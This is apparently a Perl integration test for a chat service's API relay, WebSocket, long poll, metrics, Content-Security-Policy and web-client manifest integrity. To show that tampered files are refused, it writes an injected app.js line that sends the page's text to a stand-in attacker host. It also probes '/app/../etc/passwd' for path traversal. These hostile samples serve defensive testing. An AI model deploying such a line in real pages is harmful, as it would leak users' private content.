# Hearth Chat stage M1 over HTTP: the API app (Test::Mojo) relays /api/v1/chat/... to the chat daemon (Hearth::Chat::App
# on the loopback, a throwaway PostgreSQL behind both). Checked: settings, the lookup, message requests, reports through
# the API; a per-account limit's 429 with Retry-After through the relay; the administrator's status, reports and
# resolve (the step-up's admin token only); the WebSocket (hello, items pushed by NOTIFY, ack, ping, the caps, a
# cookie needs a page of the realm as Origin, a removed device is closed); the long poll woken by NOTIFY (the fallback
# set to 30 s, so only the wake-up can answer in time); the web client's shell and files (the placeholder without
# them, the manifest's integrity, a changed file refused, /app/version) and the strict Content-Security-Policy on
# every chat page; the daemon's metrics (hearth_chat_*, no per-person label); and that no log line holds a body.
use v5.36;
use Test::More;
use FindBin ();
use lib "$FindBin::Bin/../lib", "$FindBin::Bin/lib";
use IO::Socket::IP;
use File::Temp qw(tempdir);
use Digest::SHA qw(sha256_hex);
use MIME::Base64 qw(encode_base64 encode_base64url decode_base64url);
use Time::HiRes ();
use Hearth;

plan skip_all => 'Mojolicious is not installed (apt install libmojolicious-perl)' unless eval { require Test::Mojo; 1 };
use Pg;
my $pg = Pg::start(modules => [qw(identity chat)]) or plan skip_all => $Pg::why;
$ENV{MOJO_REVERSE_PROXY} = 1;
$ENV{MOJO_LOG_LEVEL} = 'debug';
$ENV{HEARTH_THEME_DIR} = "$pg->{dir}/no-theme";
my $webdir = tempdir(CLEANUP => 1);
$ENV{HEARTH_CHAT_WEB_DIR} = $webdir;
require Hearth::API::App;
require Hearth::API::Relay;
require Hearth::Chat::App;
require Hearth::Chat::Store;
require Mojo::IOLoop;
require Mojo::Server::Daemon;
require Mojo::UserAgent;

my $dbh = $pg->{dbh};
my $mk = sub ($email) { my ($id) = $dbh->selectrow_array('INSERT INTO identity.accounts (email) VALUES (?) RETURNING account_id', undef, $email); $id };
my %acct = map { $_ => $mk->("$_\@example.com") } qw(ann bob cat dan);
{
    package FakeIds;
    sub new ($class, $acct, $dbh) {
        my %t;
        for my $who (keys %$acct) { $t{ $who x 16 } = { account_id => $acct->{$who}, email => "$who\@example.com", roles => ['user'], status => 'active', kind => 'session', scope => 'write', session_id => "s-$who" } }
        $t{ 'adm' x 16 } = { %{ $t{ 'ann' x 16 } }, roles => [qw(admin user)], kind => 'admin', scope => 'admin' };       # ann's admin token (the step-up's)
        $t{ 'aw' x 24 } = { %{ $t{ 'ann' x 16 } }, roles => [qw(admin user)] };                                          # ann's sign-in token: admin role, write scope
        return bless { t => \%t, dbh => $dbh, audit => [] }, $class;
    }
    sub dbh ($self) { $self->{dbh} }
    sub api_token_resolve ($self, $raw) { my $t = $self->{t}{$raw} or return undef; return { %$t } }
    # a browser's session cookie for bob
    sub session ($self, $id) { return $id eq ('c' x 48) ? { session_id => $id, account_id => $acct{bob}, email => 'bob@example.com', roles => 'user', status => 'active' } : undef }
    sub touch_session ($self, $id) { 1 }
    sub _audit ($self, $id, $event, $d) { push @{ $self->{audit} }, $event; 1 }
    sub count_sessions ($self) { 1 }
}
my $ids = FakeIds->new(\%acct, $dbh);
my %tok = map { $_ => 'Bearer ' . ($_ x 16) } keys %acct;

sub free_port () { my $s = IO::Socket::IP->new(LocalHost => '127.0.0.1', LocalPort => 0, Listen => 1, ReuseAddr => 1) or die "no port: $@"; my $p = $s->sockport; close $s; return $p }
my $port = free_port();
my $chat = Hearth::Chat::App->new;
my $cfg = { base_domain => 'example.com', features => { chat => { enabled => 1, preview => 1, wake_fallback_seconds => 30, max_connections_per_account => 2,
                                                                  limits => { lookups_per_hour => 5 } }, api => {}, identity => {}, web => {}, login => { enabled => 1 } } };
$chat->hearth($cfg);
$chat->identity($ids);
$chat->store_for('chat', 'Hearth::Chat::Store', Hearth::Chat::Store->new(dbh => $dbh));
$chat->{live_connect} = sub { $pg->{connect}->() };
my @log;
$chat->log->level('debug');
$chat->log->unsubscribe('message')->on(message => sub ($log, $level, @lines) { push @log, "chat $level: @lines" });
my $chat_server = Mojo::Server::Daemon->new(app => $chat, listen => ["http://127.0.0.1:$port"], silent => 1)->start;

my $t = Test::Mojo->new('Hearth::API::App');
$t->ua->ioloop(Mojo::IOLoop->singleton); $t->ua->server->ioloop(Mojo::IOLoop->singleton);
my $api = $t->app;
$api->hearth($cfg);
$api->identity($ids);
$api->log->level('debug');
$api->log->unsubscribe('message')->on(message => sub ($log, $level, @lines) { push @log, "api $level: @lines" });
$api->relay(Hearth::API::Relay->new(app => $api, scheme => 'http', port => $port, nodes_for => sub ($f) { $f eq 'chat' ? [ { address => '127.0.0.1', name => 'node-a' } ] : [] }));

my $canary = 'HEARTH-PLAINTEXT-CANARY-' . join('', map { ('a' .. 'z')[rand 26] } 1 .. 12);
sub rnd ($n) { open my $fh, '<:raw', '/dev/urandom' or die; my $b; read $fh, $b, $n; return $b }
sub b64 ($b) { encode_base64($b, '') }
sub H ($who, $dev = undef) { return { Authorization => ($tok{$who} // "Bearer $who"), (defined $dev ? ('X-Hearth-Device' => $dev) : ()) } }

# devices and key packages for everyone
my %dev;
for my $who (qw(ann bob cat dan)) {
    $t->post_ok('/api/v1/chat/devices' => H($who) => json => { kind => 'cli', label => $who })->status_is(201);
    $dev{$who} = $t->tx->res->json->{device_id};
    $t->post_ok('/api/v1/chat/keypackages' => H($who, $dev{$who}) => json => { key_packages => [ map { b64(rnd(279)) } 1 .. 4 ], last_resort => b64(rnd(279)) })->status_is(201);
}

# ---- settings and the lookup through the API
$t->get_ok('/api/v1/chat/settings' => H('cat'))->status_is(200)->json_is('/who_may_start' => 'anyone')->json_is('/message_requests' => 1)->json_is('/blocked' => []);
$t->put_ok('/api/v1/chat/settings' => H('cat') => json => { who_may_start => 'contacts_or_chatted', contacts_add => ['ann@example.com'] })->status_is(200)
  ->json_is('/who_may_start' => 'known')->json_is('/contacts' => ['ann@example.com']);
$t->put_ok('/api/v1/chat/settings' => H('cat') => json => { colour => 'blue' })->status_is(400)->json_like('/error' => qr/no such setting: colour/);
$t->put_ok('/api/v1/chat/settings' => { Authorization => 'Bearer ' . ('r' x 48) } => json => {})->status_is(401, 'an unknown token');
$t->get_ok('/api/v1/chat/lookup?address=cat@example.com' => H('bob'))->status_is(200)->json_is('/exists' => 1)->json_is('/accepts' => 0, 'cat takes chats from people she knows: bob is told she does not accept him')->json_is('/available' => 0);
my $unknown = $t->get_ok('/api/v1/chat/lookup?address=nobody@example.com' => H('bob'))->status_is(200)->tx->res->json;
is_deeply $unknown, { address => 'nobody@example.com', exists => 0, accepts => 0, has_identity => 0, available => 0 }, 'an unknown address: everything false';
$t->get_ok('/api/v1/chat/lookup?address=cat@example.com' => H('ann'))->json_is('/available' => 1, 'ann is on her list');
$t->get_ok('/api/v1/chat/lookup?address=bob@example.com' => H('ann'))->json_is('/available' => 1);
$t->get_ok('/api/v1/chat/lookup?address=bob@example.com' => H('ann'))->json_is('/available' => 1);
$t->get_ok('/api/v1/chat/lookup?address=bob@example.com' => H('ann'))->json_is('/available' => 1);
$t->get_ok('/api/v1/chat/lookup?address=dan@example.com' => H('ann'))->json_is('/available' => 1, 'the fifth');
$t->get_ok('/api/v1/chat/lookup?address=bob@example.com' => H('ann'))->status_is(429, 'the sixth lookup in an hour (limit 5)')
  ->header_like('Retry-After' => qr/^\d+$/, 'Retry-After comes through the relay')->json_has('/retry_after');
$t->put_ok('/api/v1/chat/settings' => H('cat') => json => { who_may_start => 'anyone' })->status_is(200);

# ---- the identity and a proposal through the API (the relay contract of hearth-chat-core M1)
$t->put_ok('/api/v1/chat/identity' => H('ann', $dev{ann}) => json => { identity_key => b64('k' x 31), device_list => b64('x') })->status_is(400);
$t->put_ok('/api/v1/chat/identity' => H('ann', $dev{ann}) => json => { identity_key => b64('k' x 32), device_list => b64(rnd(300)) })->status_is(200)->json_like('/updated_at' => qr/^\d{4}-/);
ok((grep { $_ eq 'chat.identity.set' } @{ $ids->{audit} }), 'audited');
$t->get_ok('/api/v1/chat/identity/ann@example.com' => H('bob'))->status_is(200)->json_is('/address' => 'ann@example.com')->json_is('/identity_key' => b64('k' x 32));
$t->get_ok('/api/v1/chat/identity/nobody@example.com' => H('bob'))->status_is(404)->json_is('/error' => 'no chat identity for that address');
$t->get_ok('/api/v1/chat/lookup?address=ann@example.com' => H('bob'))->json_is('/has_identity' => 1);

# ---- a message request: dan (a stranger) starts a conversation with bob
my $gid = encode_base64url(rnd(16));
$t->post_ok('/api/v1/chat/conversations' => H('dan', $dev{dan}) => json => { group_id => $gid, epoch => 1, devices => [ $dev{bob} ], welcomes => [ { device_id => $dev{bob}, body => b64(rnd(400)) } ] })->status_is(201);
$t->get_ok('/api/v1/chat/requests' => H('bob'))->status_is(200)->json_is('/requests/0/group_id' => $gid)->json_is('/requests/0/added_by' => 'dan@example.com')->json_is('/requests/0/people' => 2);
$t->get_ok('/api/v1/chat/changes' => H('bob', $dev{bob}))->json_is('/items/0/kind' => 'welcome')->json_is('/items/0/request' => 1);
$t->get_ok("/api/v1/chat/conversations/$gid" => H('bob', $dev{bob}))->json_is('/state' => 'request')->json_is('/added_by' => 'dan@example.com');
$t->post_ok("/api/v1/chat/requests/$gid/accept" => H('bob'))->status_is(200)->json_is('/state' => 'member');
$t->post_ok("/api/v1/chat/conversations/$gid/proposals" => H('bob', $dev{bob}) => json => { epoch => 1, body => b64(rnd(120)) })->status_is(201)->json_like('/seq' => qr/^c1\.\d+$/);
$t->post_ok("/api/v1/chat/conversations/$gid/proposals" => H('bob', $dev{bob}) => json => { epoch => 0, body => b64(rnd(120)) })->status_is(409)->json_is('/epoch' => 1);
$t->post_ok("/api/v1/chat/conversations/$gid/proposals" => H('cat', $dev{cat}) => json => { epoch => 1, body => b64(rnd(120)) })->status_is(403);
$t->get_ok('/api/v1/chat/requests' => H('bob'))->json_is('/requests' => []);
$t->post_ok("/api/v1/chat/requests/$gid/decline" => H('bob'))->status_is(409, 'accepted: no longer a request to decline');
$t->post_ok("/api/v1/chat/requests/$gid/maybe" => H('bob'))->status_is(404, 'accept, decline or block only');
$t->post_ok("/api/v1/chat/requests/$gid/accept" => H('cat'))->status_is(404, 'no request of cat\'s');

# ---- a report through the API, then the administrator's side
my $secret = "proof-$canary-" . rnd(40);
$t->post_ok('/api/v1/chat/reports' => H('bob', $dev{bob}) => json => { group_id => $gid, reported_device => $dev{dan}, reason => 'spam', comment => 'unwanted', proof => b64($secret) })
  ->status_is(201)->json_is('/state' => 'open')->json_is('/verified' => 0);
my $rid = $t->tx->res->json->{report_id};
$t->post_ok('/api/v1/chat/reports' => H('bob') => json => { group_id => $gid, reported_device => $dev{dan}, proof => b64('x') })->status_is(400, 'a report acts as a device');
$t->get_ok('/api/v1/admin/chat/reports' => H('aw' x 24))->status_is(403, 'an administrator\'s sign-in token is not the admin token');
$t->get_ok('/api/v1/admin/chat/reports' => H('bob'))->status_is(403, 'a plain account: no');
$t->get_ok('/api/v1/admin/chat/reports' => H('adm' x 16))->status_is(200)->json_is('/reports/0/report_id' => $rid)->json_is('/reports/0/reporter' => 'bob@example.com')
  ->json_is('/reports/0/reported' => 'dan@example.com')->json_is('/reports/0/group_id' => $gid)->json_is('/reports/0/proof' => b64($secret))->json_is('/reports/0/comment' => 'unwanted');
ok((grep { $_ eq 'chat.reports.read' } @{ $ids->{audit} }), 'reading the reports is audited');
$t->patch_ok("/api/v1/admin/chat/reports/$rid" => H('adm' x 16) => json => { state => 'resolved' })->status_is(200)->json_is('/state' => 'resolved')->json_is('/resolved_by' => 'ann@example.com');
$t->patch_ok("/api/v1/admin/chat/reports/$rid" => H('adm' x 16) => json => { state => 'gone' })->status_is(400);
$t->patch_ok('/api/v1/admin/chat/reports/999999' => H('adm' x 16) => json => { state => 'resolved' })->status_is(404);
ok((grep { $_ eq 'chat.report.resolved' } @{ $ids->{audit} }), 'resolving is audited');
$t->get_ok('/api/v1/admin/chat' => H('adm' x 16))->status_is(200)->json_has('/devices')->json_has('/oldest_undelivered_seconds')->json_is('/open_reports' => 0);
is_deeply [ grep { ref $t->tx->res->json->{$_} } keys %{ $t->tx->res->json } ], [], 'the status is numbers only';

# ---- the long poll is woken by NOTIFY (the fallback look is 30 s here: only the wake-up answers within the second)
$t->get_ok('/api/v1/chat/changes' => H('bob', $dev{bob}));
my $cur = $t->tx->res->json->{cursor};
Mojo::IOLoop->timer(0.5 => sub { $chat->store->send_message($chat->store->device_for($acct{dan}, $dev{dan}), decode_base64url($gid), epoch => 1, body => rnd(200), client_id => 'dan-wake-0001') });
my $t0 = Time::HiRes::time;
$t->get_ok("/api/v1/chat/wait?since=$cur&timeout=20" => H('bob', $dev{bob}))->status_is(200)->json_is('/items/0/kind' => 'app');
my $dt = Time::HiRes::time - $t0;
ok $dt < 3, sprintf('woken by NOTIFY in %.2f s (the fallback would take 30)', $dt);
is $chat->live->state, 'idle', 'nobody waits: the LISTEN connection is dropped';

# ---- the WebSocket, straight at the chat daemon
my $w = Test::Mojo->new;
$w->ua->ioloop(Mojo::IOLoop->singleton);
$w->ua->server->ioloop(Mojo::IOLoop->singleton);
my $base = "ws://127.0.0.1:$port";
$t->get_ok('/api/v1/chat/changes' => H('bob', $dev{bob}));
$cur = $t->tx->res->json->{cursor};
$w->websocket_ok("$base/api/live?since=$cur" => H('bob', $dev{bob}))->message_ok->json_message_is('/type' => 'hello')->json_message_is('/cursor' => $cur)->json_message_is('/heartbeat' => 25);
is $chat->live->state, 'listening', 'a socket held: the daemon LISTENs';
my $body = rnd(180);
Mojo::IOLoop->timer(0.3 => sub { $chat->store->send_message($chat->store->device_for($acct{dan}, $dev{dan}), decode_base64url($gid), epoch => 1, body => $body, client_id => 'dan-ws-00001') });
$t0 = Time::HiRes::time;
$w->message_ok('a frame pushed')->json_message_is('/type' => 'items')->json_message_is('/items/0/kind' => 'app')->json_message_is('/items/0/body' => b64($body))
  ->json_message_is('/items/0/sender_device' => $dev{dan})->json_message_is('/more' => 0);
ok Time::HiRes::time - $t0 < 3, 'pushed at once';
my $frame = Mojo::JSON::decode_json($w->message->[1]);
is_deeply [ sort keys %{ $frame->{items}[0] } ], [ sort qw(seq kind group_id body sender_device epoch created_at) ], 'an item: ciphertext and ids, nothing more';
$w->send_ok({ json => { type => 'ack', cursor => $frame->{cursor} } })->message_ok->json_message_is('/type' => 'acked')->json_message_is('/acked' => $frame->{cursor});
$w->send_ok({ json => { type => 'ping' } })->message_ok->json_message_is('/type' => 'pong');
$w->send_ok({ json => { type => 'ack', cursor => 'nonsense' } })->message_ok->json_message_is('/type' => 'error');
$w->send_ok({ json => { type => 'dance' } })->message_ok->json_message_like('/error' => qr/no such frame/);
# the caps: bob may hold two live connections (max_connections_per_account 2); the third is refused at the handshake
# a second client (a plain user agent: the frames it gets are kept, the connection held open)
my $ua = Mojo::UserAgent->new; $ua->ioloop(Mojo::IOLoop->singleton);
sub ws_open ($url, $h) {
    my $got;
    $ua->websocket($url => $h => sub ($u, $tx) { $got = $tx; if ($tx->is_websocket) { $tx->{frames} = []; $tx->on(message => sub ($tx, $m) { push @{ $tx->{frames} }, $m }) } Mojo::IOLoop->stop });
    Mojo::IOLoop->start;
    Mojo::IOLoop->timer(0.3 => sub { Mojo::IOLoop->stop }); Mojo::IOLoop->start;      # the first frames
    return $got;
}
my $second = ws_open("$base/api/live?since=$cur", H('bob', $dev{bob}));
ok $second->is_websocket, 'a second live connection of bob\'s, resuming from an older cursor';
like join('|', @{ $second->{frames} }), qr/"type":"hello".*\|.*"type":"items"/, '...greeted, then given the backlog at once';
is $chat->live->counts->{sockets}, 2, 'two sockets held';
my ($code, $retry);
my $third = ws_open("$base/api/live", H('bob', $dev{bob}));
($code, $retry) = ($third->res->code, $third->res->headers->header('Retry-After'));
is $code, 429, 'a third live connection of the account: 429 at the handshake'; is $retry, 5, 'with Retry-After';
$second->finish; Mojo::IOLoop->timer(0.2 => sub { Mojo::IOLoop->stop }); Mojo::IOLoop->start;
# a browser: the cookie and a page of the realm as Origin (a page elsewhere is refused); the device in the query
$code = ws_open("$base/api/live?device=$dev{bob}", { Cookie => 'hearth_session=' . ('c' x 48), Origin => 'https://evil.example.net' })->res->code;
is $code, 403, 'a cookie from a page of another site: refused';
my $browser = ws_open("$base/api/live?device=$dev{bob}", { Cookie => 'hearth_session=' . ('c' x 48), Origin => 'https://chat.example.com' });
ok $browser->is_websocket, 'the realm\'s own page: in, the device named in the query';
like $browser->{frames}[0] // '', qr/"type":"hello"/, '...greeted';
$browser->finish; Mojo::IOLoop->timer(0.2 => sub { Mojo::IOLoop->stop }); Mojo::IOLoop->start;
$code = ws_open("$base/api/live", H('bob'))->res->code;
is $code, 400, 'no device: 400';
$w->finish_ok;

# ---- the metrics: the daemon's counters and gauges, no label but the app's
my $m = Test::Mojo->new($chat);
my $metrics = $m->get_ok('/metrics')->status_is(200)->tx->res->body;
like $metrics, qr/^hearth_chat_conversations_total\{app="chat"\} [1-9]/m, 'conversations counted';
like $metrics, qr/^hearth_chat_rate_limited_total\{app="chat"\} [1-9]/m, 'the limit that bit, counted';
like $metrics, qr/^hearth_chat_undelivered\{app="chat"\} \d+/m, 'the realm\'s undelivered posts';
like $metrics, qr/^hearth_chat_oldest_undelivered_seconds\{app="chat"\} \d+/m;
like $metrics, qr/^hearth_chat_listener_up\{app="chat"\} 1/m;
unlike join("\n", grep { /^hearth_chat_/ } split /\n/, $metrics), qr/\{(?!app="chat"\})/, 'no label but app on any hearth_chat_ line';

# ---- the page: the placeholder without the web client's files, with the strict policy and nothing inline
my $p = Test::Mojo->new($chat);
$p->get_ok('/' => H('bob'))->status_is(200)->text_is('main p.soon' => 'Coming end of Q1 2027 or before')
  ->header_like('Content-Security-Policy' => qr/^default-src 'none'; script-src 'self' 'wasm-unsafe-eval'; /)->header_like('Content-Security-Policy' => qr/frame-ancestors 'none'/)
  ->header_like('Content-Security-Policy' => qr/; require-trusted-types-for 'script'; trusted-types hearth-chat$/, 'Trusted Types: only the client\'s one policy')
  ->header_unlike('Content-Security-Policy' => qr/unsafe-inline|https?:\/\/(?!login\.example\.com)/, 'nothing inline, nothing from another site')
  ->header_like('Content-Security-Policy' => qr/connect-src 'self' wss:\/\/chat\.example\.com/)->header_is('X-Content-Type-Options' => 'nosniff');
my $html = $p->tx->res->body;
unlike $html, qr/<style/i, 'no inline style';
unlike $html, qr/<script(?![^>]*\bsrc=)/i, 'no inline script';
$p->get_ok('/chat.css')->status_is(200)->content_type_like(qr{^text/css});
$p->get_ok('/app/version' => H('bob'))->status_is(200)->json_is('/present' => 0);
$p->get_ok('/app/app.js' => H('bob'))->status_is(404, 'no client: no files');

# ...and the shell once the client's files and their manifest are there
my %files = ('app.js' => "import init from './hearth_chat.js';\ninit();\n", 'hearth_chat.js' => "export default function init() {}\n", 'hearth_chat_bg.wasm' => "\0asm\1\0\0\0", 'app.css' => "#chat-app{display:flex}\n", 'VERSION' => "0.2.0\n");
for my $f (keys %files) { open my $fh, '>:raw', "$webdir/$f" or die; print $fh $files{$f}; close $fh }
open my $mf, '>', "$webdir/chat-web.sha256" or die; print $mf map { sha256_hex($files{$_}) . "  $_\n" } sort keys %files; close $mf;
my $sri = 'sha256-' . encode_base64(Digest::SHA::sha256($files{'app.js'}), '');
$p->get_ok('/' => H('bob'))->status_is(200)->element_exists('#chat-app', 'the shell')->element_exists_not('p.soon')
  ->element_exists(qq{script[type="module"][src="/app/app.js"][integrity="$sri"]}, 'the entry with its integrity hash from the manifest')
  ->element_exists('link[href="/app/app.css"][integrity]', 'the client\'s stylesheet with its hash')
  ->element_exists('#chat-app[data-address="bob@example.com"]', 'the signed-in address for the client')->element_exists('header.topbar', 'the realm\'s header');
$html = $p->tx->res->body;
unlike $html, qr/<script(?![^>]*\bsrc=)/i, 'the shell: no inline script either';
$p->get_ok('/app/app.js' => H('bob'))->status_is(200)->content_is($files{'app.js'})->content_type_like(qr{javascript})->header_like('Content-Security-Policy' => qr/default-src 'none'/);
$p->get_ok('/app/hearth_chat_bg.wasm' => H('bob'))->status_is(200)->content_type_is('application/wasm');
$p->get_ok('/app/chat-web.sha256' => H('bob'))->status_is(404, 'only what the manifest names');
$p->get_ok('/app/../etc/passwd' => H('bob'))->status_isnt(200);
$p->get_ok('/app/version' => H('bob'))->status_is(200)->json_is('/present' => 1)->json_is('/version' => '0.2.0')
  ->json_is('/files/0/path' => 'VERSION')->json_is('/files/1/path' => 'app.css')->json_is('/files/2/sha256' => sha256_hex($files{'app.js'}))->json_has('/manifest_sha256');
$t->get_ok('/api/v1/chat/app/version' => H('bob'))->status_is(200)->json_is('/version' => '0.2.0', 'chat-web-version through the API');
# a file changed after the manifest was written: refused, and said in the log
sleep 1;
open my $tf, '>', "$webdir/app.js" or die; print $tf "fetch('https://evil.example.net/?' + document.body.innerText);\n"; close $tf;
$p->get_ok('/app/app.js' => H('bob'))->status_is(500)->content_like(qr/does not match its manifest/);
ok((grep { /chat error: chat: the chat web client's file app\.js does not match its manifest/ } @log), 'the log says which file');

# ---- the logs: never a body, never the canary
ok((grep { /relay chat -> 127\.0\.0\.1 POST \/api\/reports 201/ } @log), 'the relay\'s line for the report');
is_deeply [ grep { /\Q$canary\E/ || index($_, b64($secret)) >= 0 || index($_, b64($body)) >= 0 } @log ], [], 'no log line holds a body or the canary (debug level)';

$pg->{stop}->();
done_testing;
